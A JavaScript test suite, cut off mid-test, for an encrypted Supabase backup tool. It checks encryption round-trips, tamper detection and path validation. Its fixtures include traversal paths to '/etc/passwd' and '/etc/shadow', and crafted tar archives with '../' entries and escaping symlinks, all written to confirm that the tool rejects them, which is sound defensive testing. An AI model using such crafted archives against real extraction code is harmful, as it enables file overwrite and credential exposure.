import assert from "node:assert/strict";
import { spawn } from "node:child_process";
import { createHash } from "node:crypto";
import { mkdir, mkdtemp, open, readdir, readFile, rm, stat, symlink, link, unlink, writeFile } from "node:fs/promises";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import { gzipSync } from "node:zlib";
import {
  BACKUP_AUTH_TAG_BYTES,
  BACKUP_FORMAT,
  decryptArchive,
  encryptArchive,
  getExclusiveNoFollowFlags,
  getReadOnlyNoFollowFlags,
  readBackupHeader,
} from "../scripts/backup-crypto.mjs";
import {
  assertSafePath,
  assertSafeRegularFile,
  childEnv as verifyChildEnv,
  ensureSafeArchiveEntry,
  hashVerifiedPayloadFile,
  openVerifiedPayloadFile,
  readVerifiedPayloadFile,
  resolveSafePath,
  sanitizeErrorMessage as sanitizeVerifyError,
  validateAuthUsersExport,
  validateDumpSqlSecurity,
  verifyBackupArchive,
  verifyManifest,
} from "../scripts/verify-supabase-backup.mjs";
import {
  captureAuthUsers,
  captureMigrations,
  childEnv as createChildEnv,
  createTarball,
  databaseEnv,
  databaseDumpArgs,
  main as runCreateBackup,
  parseArgs,
  safeRelativePath,
  sanitizeAuthMetadata,
  sanitizeErrorMessage as sanitizeCreateError,
  sanitizeHost,
} from "../scripts/create-supabase-backup.mjs";

test("backup limita explicitamente pg_dump ao schema público", () => {
  const args = databaseDumpArgs("/tmp/partiu/database.dump");
  assert.ok(args.includes("--schema=public"));
  assert.ok(args.includes("--format=custom"));
  assert.equal(args.at(-1), "--file=/tmp/partiu/database.dump");
  assert.equal(args.some((arg) => arg.startsWith("--exclude-schema=")), false);
});

test("backup cifrado faz round-trip e preserva metadados sem expor o conteúdo", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-backup-crypto-"));
  const source = join(directory, "payload.tar.gz");
  const encrypted = join(directory, "backup.partiu-backup");
  const restored = join(directory, "restored.tar.gz");
  const payload = Buffer.from("fixture de backup local\n", "utf8");
  try {
    await writeFile(source, payload, { mode: 0o600 });
    const digest = createHash("sha256").update(payload).digest("hex");
    await encryptArchive({
      archivePath: source,
      outputPath: encrypted,
      passphrase: "uma-passphrase-local-segura",
      metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
    });
    const header = await readBackupHeader(encrypted);
    assert.equal(header.format, "partiu-supabase-backup-v1");
    assert.equal(header.archiveSha256, digest);
    assert.notEqual((await readFile(encrypted)).toString("utf8").includes(payload.toString("utf8")), true);
    await decryptArchive({ inputPath: encrypted, outputPath: restored, passphrase: "uma-passphrase-local-segura" });
    assert.deepEqual(await readFile(restored), payload);
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("backup rejeita passphrase curta e alteração no payload autenticado", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-backup-crypto-"));
  const source = join(directory, "payload.tar.gz");
  const encrypted = join(directory, "backup.partiu-backup");
  const tampered = join(directory, "tampered.partiu-backup");
  try {
    await writeFile(source, Buffer.from("fixture"), { mode: 0o600 });
    await assert.rejects(
      encryptArchive({ archivePath: source, outputPath: encrypted, passphrase: "curta" }),
      /pelo menos 16 caracteres/,
    );
    await encryptArchive({ archivePath: source, outputPath: encrypted, passphrase: "uma-passphrase-local-segura" });
    const bytes = await readFile(encrypted);
    bytes[bytes.length - 17] ^= 1;
    await writeFile(tampered, bytes, { mode: 0o600 });
    await assert.rejects(
      decryptArchive({ inputPath: tampered, outputPath: join(directory, "nope"), passphrase: "uma-passphrase-local-segura" }),
    );
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

function createCraftedTar(entries) {
  const chunks = [];
  for (const { name, content = "", typeFlag = "0", linkName = "" } of entries) {
    const data = Buffer.from(content);
    const header = Buffer.alloc(512);
    header.write(name, 0, 100, "utf8");
    header.write("0000644\0", 100, 8, "utf8");
    header.write("0000000\0", 108, 8, "utf8");
    header.write("0000000\0", 116, 8, "utf8");
    header.write(`${data.length.toString(8).padStart(11, "0")}\0`, 124, 12, "utf8");
    header.write(`${Math.floor(Date.now() / 1000).toString(8).padStart(11, "0")}\0`, 136, 12, "utf8");
    header.fill(0x20, 148, 156);
    header.write(typeFlag, 156, 1, "utf8");
    if (linkName) header.write(linkName, 157, 100, "utf8");
    header.write("ustar\0", 257, 6, "utf8");
    header.write("00", 263, 2, "utf8");
    let checksum = 0;
    for (let i = 0; i < 512; i += 1) checksum += header[i];
    header.write(`${checksum.toString(8).padStart(6, "0")}\0 `, 148, 8, "utf8");
    chunks.push(header, data);
    const pad = 512 - (data.length % 512);
    if (pad < 512) chunks.push(Buffer.alloc(pad));
  }
  chunks.push(Buffer.alloc(1024));
  return gzipSync(Buffer.concat(chunks));
}

async function createSyntheticBackupPayload(payloadDir, manifestMutator = (m) => m) {
  const dbContent = Buffer.from("SYNTHETIC_DATABASE_DUMP", "utf8");
  const authContent = Buffer.from(JSON.stringify({ users: [] }), "utf8");
  const migrationContent = Buffer.from("CREATE TABLE test();", "utf8");
  const storageContent = Buffer.from("SYNTHETIC_IMAGE_BYTES", "utf8");

  const dbSha = createHash("sha256").update(dbContent).digest("hex");
  const authSha = createHash("sha256").update(authContent).digest("hex");
  const migrationSha = createHash("sha256").update(migrationContent).digest("hex");
  const storageSha = createHash("sha256").update(storageContent).digest("hex");

  await mkdir(join(payloadDir, "migrations"), { recursive: true, mode: 0o700 });
  await mkdir(join(payloadDir, "storage", "booking-attachments"), { recursive: true, mode: 0o700 });

  await writeFile(join(payloadDir, "database.dump"), dbContent);
  await writeFile(join(payloadDir, "auth-users.json"), authContent);
  await writeFile(join(payloadDir, "migrations", "202609230000_init.sql"), migrationContent);
  await writeFile(join(payloadDir, "storage", "booking-attachments", "file.png"), storageContent);

  const manifest = {
    formatVersion: 1,
    kind: "partiu-operational-backup",
    capturedAt: new Date().toISOString(),
    projectHost: "127.0.0.1:54321",
    database: {
      file: "database.dump",
      bytes: dbContent.byteLength,
      sha256: dbSha,
      restore: "pg_restore database.dump",
    },
    auth: {
      file: "auth-users.json",
      bytes: authContent.byteLength,
      sha256: authSha,
      count: 0,
      note: "metadata only",
    },
    migrations: [
      {
        file: "migrations/202609230000_init.sql",
        bytes: migrationContent.byteLength,
        sha256: migrationSha,
      },
    ],
    storage: [
      {
        id: "booking-attachments",
        name: "booking-attachments",
        public: false,
        objects: [
          {
            bucket: "booking-attachments",
            path: "file.png",
            archiveFile: "storage/booking-attachments/file.png",
            contentType: "image/png",
            bytes: storageContent.byteLength,
            sha256: storageSha,
          },
        ],
      },
    ],
    safety: { sourceReadOnly: true },
  };

  const finalManifest = manifestMutator(manifest) ?? manifest;
  await writeFile(join(payloadDir, "manifest.json"), `${JSON.stringify(finalManifest, null, 2)}\n`);
  return { finalManifest, dbSha, authSha, migrationSha, storageSha };
}

function runTar(args, cwd) {
  return new Promise((resolvePromise, reject) => {
    const child = spawn("tar", args, { cwd, stdio: ["ignore", "pipe", "pipe"] });
    let stderr = "";
    child.stderr.on("data", (chunk) => { stderr += chunk; });
    child.once("error", (error) => reject(error));
    child.once("close", (code) => code === 0 ? resolvePromise() : reject(new Error(`tar falhou: ${stderr}`)));
  });
}

test("assertSafePath e ensureSafeArchiveEntry rejeitam caminhos absolutos, traversal, vazios e inválidos", () => {
  const invalidPaths = [
    "/etc/passwd",
    "/database.dump",
    "../database.dump",
    "../../etc/passwd",
    "./../database.dump",
    "foo/../../bar",
    "foo/./bar",
    "foo//bar",
    "C:/Windows/system.ini",
    "C:\\Windows\\system.ini",
    "\\\\server\\share",
    "foo\\bar",
    "foo\0bar",
    "foo\nbar",
    "foo\rbar",
    " foo",
    "foo ",
    "",
    "   ",
    null,
    undefined,
    123,
    "..",
  ];

  for (const invalid of invalidPaths) {
    assert.throws(
      () => assertSafePath(invalid),
      /entrada insegura/,
      `assertSafePath deveria rejeitar: ${String(invalid)}`,
    );
    assert.throws(
      () => ensureSafeArchiveEntry(invalid),
      /entrada insegura/,
      `ensureSafeArchiveEntry deveria rejeitar: ${String(invalid)}`,
    );
  }

  // assertSafePath rejeita "." e "./" e diretórios terminados em "/" (manifest paths devem ser arquivos)
  assert.throws(() => assertSafePath("."), /entrada insegura/);
  assert.throws(() => assertSafePath("./"), /entrada insegura/);
  assert.throws(() => assertSafePath("database.dump/"), /entrada insegura/);
  assert.throws(() => assertSafePath("migrations/"), /entrada insegura/);

  // ensureSafeArchiveEntry permite raiz "." e "./" no tar e diretórios com barra final
  assert.equal(ensureSafeArchiveEntry("."), "");
  assert.equal(ensureSafeArchiveEntry("./"), "");
  assert.equal(ensureSafeArchiveEntry("migrations/"), "migrations/");
  assert.equal(ensureSafeArchiveEntry("./migrations/"), "migrations/");

  // Caminhos válidos são preservados e normalizados
  assert.equal(assertSafePath("database.dump"), "database.dump");
  assert.equal(assertSafePath("./database.dump"), "database.dump");
  assert.equal(assertSafePath("auth-users.json"), "auth-users.json");
  assert.equal(assertSafePath("migrations/202609230000_init.sql"), "migrations/202609230000_init.sql");
  assert.equal(assertSafePath("storage/booking-attachments/file.png"), "storage/booking-attachments/file.png");

  assert.equal(ensureSafeArchiveEntry("database.dump"), "database.dump");
  assert.equal(ensureSafeArchiveEntry("./database.dump"), "database.dump");
});

test("resolveSafePath accepts safe filenames beginning with two dots but rejects traversal segments", () => {
  const baseDir = join(tmpdir(), "partiu-safe-path-test");
  assert.equal(resolveSafePath(baseDir, "..safe-data.json"), join(baseDir, "..safe-data.json"));
  assert.throws(() => resolveSafePath(baseDir, "../escape.json"), /entrada insegura/);
});

test("verifyManifest aceita backup sintético válido e preserva o comportamento existente", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-verify-valid-"));
  const payloadDir = join(directory, "payload");
  await mkdir(payloadDir, { recursive: true, mode: 0o700 });
  try {
    await createSyntheticBackupPayload(payloadDir);
    const verified = await verifyManifest(payloadDir);
    assert.equal(verified.manifest.formatVersion, 1);
    assert.equal(verified.migrationCount, 1);
    assert.equal(verified.objectCount, 1);
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("verifyManifest rejeita caminhos não confiáveis em database.file", async () => {
  const invalidDatabaseFiles = [
    "/etc/passwd",
    "../database.dump",
    "../../etc/passwd",
    "./../database.dump",
    "",
    "   ",
    null,
    undefined,
    ".",
    "./",
    "..",
    "database\\dump",
    "database\0dump",
    "database.dump/",
  ];

  for (const badPath of invalidDatabaseFiles) {
    const directory = await mkdtemp(join(tmpdir(), "partiu-verify-bad-db-"));
    const payloadDir = join(directory, "payload");
    await mkdir(payloadDir, { recursive: true, mode: 0o700 });
    try {
      await createSyntheticBackupPayload(payloadDir, (manifest) => {
        manifest.database.file = badPath;
        return manifest;
      });
      await assert.rejects(
        verifyManifest(payloadDir),
        /entrada insegura/,
        `Deveria rejeitar database.file: ${String(badPath)}`,
      );
    } finally {
      await rm(directory, { recursive: true, force: true });
    }
  }
});

test("verifyManifest rejeita caminhos não confiáveis em auth.file", async () => {
  const invalidAuthFiles = [
    "/etc/shadow",
    "../auth-users.json",
    "../../etc/shadow",
    "",
    "   ",
    null,
    ".",
    "./",
    "auth\\users.json",
  ];

  for (const badPath of invalidAuthFiles) {
    const directory = await mkdtemp(join(tmpdir(), "partiu-verify-bad-auth-"));
    const payloadDir = join(directory, "payload");
    await mkdir(payloadDir, { recursive: true, mode: 0o700 });
    try {
      await createSyntheticBackupPayload(payloadDir, (manifest) => {
        manifest.auth.file = badPath;
        return manifest;
      });
      await assert.rejects(
        verifyManifest(payloadDir),
        /entrada insegura/,
        `Deveria rejeitar auth.file: ${String(badPath)}`,
      );
    } finally {
      await rm(directory, { recursive: true, force: true });
    }
  }
});

test("verifyManifest rejeita caminhos não confiáveis em migration.file", async () => {
  const invalidMigrationFiles = [
    "/etc/passwd",
    "../migration.sql",
    "migrations/../../etc/passwd",
    "",
    null,
    ".",
    "migrations\\01.sql",
  ];

  for (const badPath of invalidMigrationFiles) {
    const directory = await mkdtemp(join(tmpdir(), "partiu-verify-bad-mig-"));
    const payloadDir = join(directory, "payload");
    await mkdir(payloadDir, { recursive: true, mode: 0o700 });
    try {
      await createSyntheticBackupPayload(payloadDir, (manifest) => {
        manifest.migrations = [{ file: badPath, bytes: 0, sha256: "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855" }];
        return manifest;
      });
      await assert.rejects(
        verifyManifest(payloadDir),
        /entrada insegura/,
        `Deveria rejeitar migration.file: ${String(badPath)}`,
      );
    } finally {
      await rm(directory, { recursive: true, force: true });
    }
  }
});

test("verifyManifest rejeita caminhos não confiáveis em object.archiveFile", async () => {
  const invalidArchiveFiles = [
    "/etc/passwd",
    "../object.png",
    "storage/../../etc/passwd",
    "",
    null,
    ".",
    "./",
    "storage\\object.png",
  ];

  for (const badPath of invalidArchiveFiles) {
    const directory = await mkdtemp(join(tmpdir(), "partiu-verify-bad-obj-"));
    const payloadDir = join(directory, "payload");
    await mkdir(payloadDir, { recursive: true, mode: 0o700 });
    try {
      await createSyntheticBackupPayload(payloadDir, (manifest) => {
        manifest.storage[0].objects[0].archiveFile = badPath;
        return manifest;
      });
      await assert.rejects(
        verifyManifest(payloadDir),
        /entrada insegura/,
        `Deveria rejeitar object.archiveFile: ${String(badPath)}`,
      );
    } finally {
      await rm(directory, { recursive: true, force: true });
    }
  }
});

test("verifyBackupArchive valida backup cifrado válido e rejeita manifesto ou entradas tar maliciosas", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-verify-e2e-"));
  const stagingDir = join(directory, "staging");
  const validArchive = join(directory, "valid.tar.gz");
  const encryptedValid = join(directory, "valid.partiu-backup");

  const maliciousArchive = join(directory, "malicious.tar.gz");
  const encryptedMalicious = join(directory, "malicious.partiu-backup");

  const evilTarArchive = join(directory, "evil-entry.tar.gz");
  const encryptedEvilTar = join(directory, "evil-entry.partiu-backup");

  const passphrase = "uma-passphrase-local-segura";

  try {
    // 1. Backup válido round-trip end-to-end
    await mkdir(stagingDir, { recursive: true, mode: 0o700 });
    await createSyntheticBackupPayload(stagingDir);
    await runTar(["-czf", validArchive, "-C", stagingDir, "."], stagingDir);
    const validDigest = createHash("sha256").update(await readFile(validArchive)).digest("hex");
    await encryptArchive({
      archivePath: validArchive,
      outputPath: encryptedValid,
      passphrase,
      metadata: { archiveSha256: validDigest, projectHost: "127.0.0.1:54321" },
    });
    const result = await verifyBackupArchive({ input: encryptedValid, passphrase });
    assert.equal(result.verified.manifest.formatVersion, 1);
    assert.equal(result.verified.migrationCount, 1);
    assert.equal(result.verified.objectCount, 1);

    // 2. Backup cifrado com caminho não confiável no manifest (database.file com traversal)
    const badManifestStaging = join(directory, "bad-manifest-staging");
    await mkdir(badManifestStaging, { recursive: true, mode: 0o700 });
    await createSyntheticBackupPayload(badManifestStaging, (manifest) => {
      manifest.database.file = "../../../etc/passwd";
      return manifest;
    });
    await runTar(["-czf", maliciousArchive, "-C", badManifestStaging, "."], badManifestStaging);
    const malDigest = createHash("sha256").update(await readFile(maliciousArchive)).digest("hex");
    await encryptArchive({
      archivePath: maliciousArchive,
      outputPath: encryptedMalicious,
      passphrase,
      metadata: { archiveSha256: malDigest, projectHost: "127.0.0.1:54321" },
    });
    await assert.rejects(
      verifyBackupArchive({ input: encryptedMalicious, passphrase }),
      /entrada insegura/,
    );

    // 3. Backup cifrado contendo entrada com traversal no arquivo tar (rejeição antes da extração)
    const evilTarBytes = createCraftedTar([
      { name: "../evil.txt", content: "payload malicioso" },
      { name: "manifest.json", content: "{}" },
    ]);
    await writeFile(evilTarArchive, evilTarBytes);
    const evilDigest = createHash("sha256").update(evilTarBytes).digest("hex");
    await encryptArchive({
      archivePath: evilTarArchive,
      outputPath: encryptedEvilTar,
      passphrase,
      metadata: { archiveSha256: evilDigest, projectHost: "127.0.0.1:54321" },
    });
    await assert.rejects(
      verifyBackupArchive({ input: encryptedEvilTar, passphrase }),
      /entrada insegura/,
    );
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("verifyBackupArchive rejects symbolic links before extracting archive entries", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-verify-symlink-"));
  const archive = join(directory, "symlink.tar.gz");
  const encrypted = join(directory, "symlink.partiu-backup");
  const escapeDirectory = join(directory, "outside-payload");
  const escapedFile = join(escapeDirectory, "escaped.txt");
  const passphrase = "uma-passphrase-local-segura";

  try {
    await mkdir(escapeDirectory, { recursive: true, mode: 0o700 });
    const tarBytes = createCraftedTar([
      { name: "safe-link", typeFlag: "2", linkName: "../outside-payload" },
      { name: "safe-link/escaped.txt", content: "outside the extraction root" },
      { name: "manifest.json", content: "{}" },
    ]);
    await writeFile(archive, tarBytes, { mode: 0o600 });
    const digest = createHash("sha256").update(tarBytes).digest("hex");
    await encryptArchive({
      archivePath: archive,
      outputPath: encrypted,
      passphrase,
      metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
    });

    await assert.rejects(
      verifyBackupArchive({ input: encrypted, passphrase }),
      /links ou tipos de arquivo não suportados/,
    );
    await assert.rejects(readFile(escapedFile), { code: "ENOENT" });
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("round-trip sintético completo sem banco real: empacota, cifra, decifra e valida integridade ponta a ponta", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-roundtrip-e2e-"));
  const stagingDir = join(directory, "staging");
  const plainArchive = join(directory, "payload.tar.gz");
  const encryptedArchive = join(directory, "backup.partiu-backup");
  const decryptedArchive = join(directory, "decrypted.tar.gz");
  const restoredPayloadDir = join(directory, "restored-payload");
  const passphrase = "passphrase-teste-sintetico-123456";

  try {
    await mkdir(stagingDir, { recursive: true, mode: 0o700 });
    await mkdir(restoredPayloadDir, { recursive: true, mode: 0o700 });

    const { finalManifest, dbSha, authSha, migrationSha, storageSha } = await createSyntheticBackupPayload(stagingDir);
    const tarResult = await createTarball(stagingDir, plainArchive);

    const encryptResult = await encryptArchive({
      archivePath: plainArchive,
      outputPath: encryptedArchive,
      passphrase,
      metadata: {
        archiveSha256: tarResult.sha256,
        projectHost: "127.0.0.1:54321",
        createdAt: finalManifest.capturedAt,
      },
    });

    assert.equal(encryptResult.header.format, BACKUP_FORMAT);
    assert.equal(encryptResult.header.authTagBytes, BACKUP_AUTH_TAG_BYTES);
    assert.equal(encryptResult.header.archiveSha256, tarResult.sha256);

    const header = await readBackupHeader(encryptedArchive);
    assert.equal(header.format, "partiu-supabase-backup-v1");
    assert.equal(header.algorithm, "aes-256-gcm");
    assert.equal(header.archiveSha256, tarResult.sha256);
    assert.equal(header.projectHost, "127.0.0.1:54321");

    const decryptResult = await decryptArchive({
      inputPath: encryptedArchive,
      outputPath: decryptedArchive,
      passphrase,
    });
    assert.equal(decryptResult.bytes, tarResult.bytes);

    const decryptedHash = createHash("sha256").update(await readFile(decryptedArchive)).digest("hex");
    assert.equal(decryptedHash, tarResult.sha256);

    const verified = await verifyBackupArchive({
      input: encryptedArchive,
      passphrase,
    });
    assert.equal(verified.verified.manifest.formatVersion, 1);
    assert.equal(verified.verified.migrationCount, 1);
    assert.equal(verified.verified.objectCount, 1);
    assert.equal(verified.decrypted.bytes, tarResult.bytes);

    await runTar(["-xzf", decryptedArchive, "-C", restoredPayloadDir], restoredPayloadDir);
    const restoredManifest = JSON.parse(await readFile(join(restoredPayloadDir, "manifest.json"), "utf8"));
    assert.deepEqual(restoredManifest, finalManifest);

    const restoredDbSha = createHash("sha256").update(await readFile(join(restoredPayloadDir, "database.dump"))).digest("hex");
    const restoredAuthSha = createHash("sha256").update(await readFile(join(restoredPayloadDir, "auth-users.json"))).digest("hex");
    const restoredMigSha = createHash("sha256").update(await readFile(join(restoredPayloadDir, "migrations", "202609230000_init.sql"))).digest("hex");
    const restoredStorageSha = createHash("sha256").update(await readFile(join(restoredPayloadDir, "storage", "booking-attachments", "file.png"))).digest("hex");

    assert.equal(restoredDbSha, dbSha);
    assert.equal(restoredAuthSha, authSha);
    assert.equal(restoredMigSha, migrationSha);
    assert.equal(restoredStorageSha, storageSha);
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("chave incorreta: decryptArchive e verifyBackupArchive rejeitam passphrase errada ou curta sem produzir saída", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-wrongkey-"));
  const stagingDir = join(directory, "staging");
  const archive = join(directory, "archive.tar.gz");
  const encrypted = join(directory, "backup.partiu-backup");
  const restored = join(directory, "restored.tar.gz");
  const correctPassphrase = "passphrase-correta-longa-123456";
  const wrongPassphrase = "passphrase-incorreta-mas-longa-789012";

  try {
    await mkdir(stagingDir, { recursive: true, mode: 0o700 });
    await createSyntheticBackupPayload(stagingDir);
    await runTar(["-czf", archive, "-C", stagingDir, "."], stagingDir);
    const digest = createHash("sha256").update(await readFile(archive)).digest("hex");
    await encryptArchive({
      archivePath: archive,
      outputPath: encrypted,
      passphrase: correctPassphrase,
      metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
    });

    // 1. decryptArchive com chave incorreta deve falhar e não escrever o arquivo
    await assert.rejects(
      decryptArchive({ inputPath: encrypted, outputPath: restored, passphrase: wrongPassphrase }),
      /Falha na autenticação ou descriptografia|unable to authenticate/i,
    );
    await assert.rejects(readFile(restored), { code: "ENOENT" });
    assert.deepEqual(
      (await readdir(directory)).filter((name) => name.startsWith("restored.tar.gz.tmp-")),
      [],
      "descriptografia não pode deixar plaintext parcial após falha de autenticação",
    );

    // 2. verifyBackupArchive com chave incorreta deve falhar
    await assert.rejects(
      verifyBackupArchive({ input: encrypted, passphrase: wrongPassphrase }),
      /Falha na autenticação ou descriptografia|unable to authenticate/i,
    );

    // 3. Passphrase curta (< 16 caracteres) deve ser rejeitada em todas as operações
    for (const shortSecret of ["curta", "123456789012345", ""]) {
      await assert.rejects(
        decryptArchive({ inputPath: encrypted, outputPath: restored, passphrase: shortSecret }),
        /pelo menos 16 caracteres/,
      );
      await assert.rejects(
        verifyBackupArchive({ input: encrypted, passphrase: shortSecret }),
        /pelo menos 16 caracteres/,
      );
      await assert.rejects(
        encryptArchive({ archivePath: archive, outputPath: join(directory, "nope"), passphrase: shortSecret }),
        /pelo menos 16 caracteres/,
      );
    }

    // 4. Passphrase de tipo inválido (não-string) deve ser rejeitada
    for (const invalidSecret of [null, undefined, 12345678901234567]) {
      await assert.rejects(
        decryptArchive({ inputPath: encrypted, outputPath: restored, passphrase: invalidSecret }),
        /pelo menos 16 caracteres/,
      );
    }
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("adulteração: detecta e rejeita adulteração de magic, cabeçalho JSON, metadados, ciphertext e auth tag", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-tamper-crypto-"));
  const stagingDir = join(directory, "staging");
  const archive = join(directory, "archive.tar.gz");
  const encrypted = join(directory, "backup.partiu-backup");
  const passphrase = "passphrase-teste-adulteracao-1234";

  try {
    await mkdir(stagingDir, { recursive: true, mode: 0o700 });
    await createSyntheticBackupPayload(stagingDir);
    await runTar(["-czf", archive, "-C", stagingDir, "."], stagingDir);
    const digest = createHash("sha256").update(await readFile(archive)).digest("hex");
    await encryptArchive({
      archivePath: archive,
      outputPath: encrypted,
      passphrase,
      metadata: { archiveSha256: digest, projectHost: "127.0.0.1:54321" },
    });

    const originalBytes = await readFile(encrypted);
    const magic = "partiu-supabase-backup-v1\n";
    const headerEnd = originalBytes.indexOf(0x0a, magic.length);
    const headerJson = originalBytes.subarray(magic.length, headerEnd).toString("utf8");
    const payload = originalBytes.subarray(headerEnd + 1);
    const parsedHeader = JSON.parse(headerJson);

    // 1. Magic corrompido
    const badMagicFile = join(directory, "bad-magic.partiu-backup");
    const badMagicBytes = Buffer.concat([Buffer.from("invalid-format-v1\n", "utf8"), originalBytes.subarray(magic.length)]);
    await writeFile(badMagicFile, badMagicBytes);
    await assert.rejects(readBackupHeader(badMagicFile), /não é um backup Partiu reconhecido/);
    await assert.rejects(
      decryptArchive({ inputPath: badMagicFile, outputPath: join(directory, "out"), passphrase }),
      /não é um backup Partiu reconhecido/,
    );

    // 2. Cabeçalho JSON inválido
    const badJsonFile = join(directory, "bad-json.partiu-backup");
    const badJsonBytes = Buffer.concat([Buffer.from(magic, "utf8"), Buffer.from("{invalid_json}\n", "utf8"), payload]);
    await writeFile(badJsonFile, badJsonBytes);
    await assert.rejects(readBackupHeader(badJsonFile), /Cabeçalho JSON do backup inválido/);

    // 3. Cabeçalho incompleto (sem quebra de linha após JSON)
    const incompleteHeaderFile = join(directory, "incomplete-hdr.partiu-backup");
    const incompleteBytes = Buffer.concat([Buffer.from(magic, "utf8"), Buffer.from('{"format":"partiu-supabase-backup-v1"}')]);
    await writeFile(incompleteHeaderFile, incompleteBytes);
    await assert.rejects(readBackupHeader(incompleteHeaderFile), /Cabeçalho do backup incompleto/);

    // 4. Formato incompatível
    const badFormatFile = join(directory, "bad-format.partiu-backup");
    const badFormatHeader = { ...parsedHeader, format: "unsupported-v9" };
    await writeFile(badFormatFile, Buffer.concat([
      Buffer.from(magic, "utf8"),
      Buffer.from(`${JSON.stringify(badFormatHeader)}\n`, "utf8"),
      payload,
    ]));
    await assert.rejects(readBackupHeader(badFormatFile), /Formato de backup desconhecido ou incompatível/);

    // 5. Algoritmo incompatível
    const badAlgoFile = join(directory, "bad-algo.partiu-backup");
    const badAlgoHeader = { ...parsedHeader, algorithm: "aes-128-cbc" };
    await writeFile(badAlgoFile, Buffer.concat([
      Buffer.from(magic, "utf8"),
      Buffer.from(`${JSON.stringify(badAlgoHeader)}\n`, "utf8"),
      payload,
    ]));
    await assert.rejects(readBackupHeader(badAlgoFile), /Formato de backup desconhecido ou incompatível/);

    // 6. Tamanho de autenticação incompatível
    const badAuthTagFile = join(directory, "bad-authtag.partiu-backup");
    const badAuthTagHeader = { ...parsedHeader, authTagBytes: 8 };
    await writeFile(badAuthTagFile, Buffer.concat([
      Buffer.from(magic, "utf8"),
      Buffer.from(`${JSON.stringify(badAuthTagHeader)}\n`, "utf8"),
      payload,
    ]));
    await assert.rejects(readBackupHeader(badAuthTagFile), /Tamanho de autenticação do backup incompatível/);

    // 7. Tamanho cifrado discrepante no cabeçalho
    const badCipherBytesFile = join(directory, "bad-cipherbytes.partiu-backup");
    const badCipherHeader = { ...parsedHeader, ciphertextBytes: parsedHeader.ciphertextBytes + 10 };
    await writeFile(badCipherBytesFile, Buffer.concat([
      Buffer.from(magic, "utf8"),
      Buffer.from(`${JSON.stringify(badCipherHeader)}\n`, "utf8"),
      payload,
    ]));
    await assert.rejects(readBackupHeader(badCipherBytesFile), /Tamanho do payload não corresponde/);

    const truncatedTagFile = join(directory, "truncated-tag.partiu-backup");
    await writeFile(truncatedTagFile, originalBytes.subarray(0, -1));
    await assert.rejects(readBackupHeader(truncatedTagFile), /Tamanho do payload não corresponde/);

    const trailingBytesFile = join(directory, "trailing-bytes.partiu-backup");
    await writeFile(trailingBytesFile, Buffer.concat([originalBytes, Buffer.from([0])]));
    await assert.rejects(readBackupHeader(trailingBytesFile), /Tamanho do payload não corresponde/);

    // 8. Tamanho original restaurado discrepante
    const badArchiveBytesFile = join(directory, "bad-archivebytes.partiu-backup");
    const badArchiveHeader = { ...parsedHeader, archiveBytes: parsedHeader.archiveBytes + 999 };
    await writeFile(badArchiveBytesFile, Buffer.concat([
      Buffer.from(magic, "utf8"),
      Buffer.from(`${JSON.stringify(badArchiveHeader)}\n`, "utf8"),
      payload,
    ]));
    await assert.rejects(
      decryptArchive({ inputPath: badArchiveBytesFile, outputPath: join(directory, "out"), passphrase }),
      /Tamanho do arquivo restaurado não confere com o backup/,
    );

    // 9. Adulteração de 1 byte no corpo cifrado (ciphertext)
    const tamperedCipherFile = join(directory, "tampered-cipher.partiu-backup");
    const tamperedCipherBytes = Buffer.from(originalBytes);
    tamperedCipherBytes[headerEnd + 5] ^= 0x42;
    await writeFile(tamperedCipherFile, tamperedCipherBytes);
    await assert.rejects(
      decryptArchive({ inputPath: tamperedCipherFile, outputPath: join(directory, "out"), passphrase }),
      /Falha na autenticação ou descriptografia|unable to authenticate/i,
    );
    await assert.rejects(
      verifyBackupArchive({ input: tamperedCipherFile, passphrase }),
      /Falha na autenticação ou descriptografia|unable to authenticate/i,
    );

    // 10. Adulteração de 1 byte no auth tag (últimos 16 bytes)
    const tamperedTagFile = join(directory, "tampered-tag.partiu-backup");
    const tamperedTagBytes = Buffer.from(originalBytes);
    tamperedTagBytes[tamperedTagBytes.length - 1] ^= 0x01;
    await writeFile(tamperedTagFile, tamperedTagBytes);
    await assert.rejects(
      decryptArchive({ inputPath: tamperedTagFile, outputPath: join(directory, "out"), passphrase }),
      /Falha na autenticação ou descriptografia|unable to authenticate/i,
    );
    await assert.rejects(
      verifyBackupArchive({ input: tamperedTagFile, passphrase }),
      /Falha na autenticação ou descriptografia|unable to authenticate/i,
    );
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("adulteração de conteúdo no arquivo: detecta corrupção de checksum do tarball, dump, auth, migration e storage", async () => {
  const directory = await mkdtemp(join(tmpdir(), "partiu-tamper-manifest-"));
  const passphrase = "passphrase-teste-adulteracao-1234";

  try {
    // 1. archiveSha256 no cabeçalho adulterado em relação ao tarball real
    {
      const stagingDir = join(directory, "staging-tar");
      const archive = join(directory, "archive-bad-sha.tar.gz");
      const encrypted = join(directory, "bad-sha.partiu-backup");
      await mkdir(stagingDir, { recursive: true, mode: 0o700 });
      await createSyntheticBackupPayload(stagingDir);
      await runTar(["-czf", archive, "-C", stagingDir, "."], stagingDir);
      await encryptArchive({
        archivePath: archive,
        outputPath: encrypted,
        passphrase,
        metadata: { archiveSha256: "0000000000000000000000000000000000000000000000000000000000000000", projectHost: "127.0.0.1:54321" },
      });
      await assert.rejects(
        verifyBackupArchive({ input: encrypted, passphrase }),
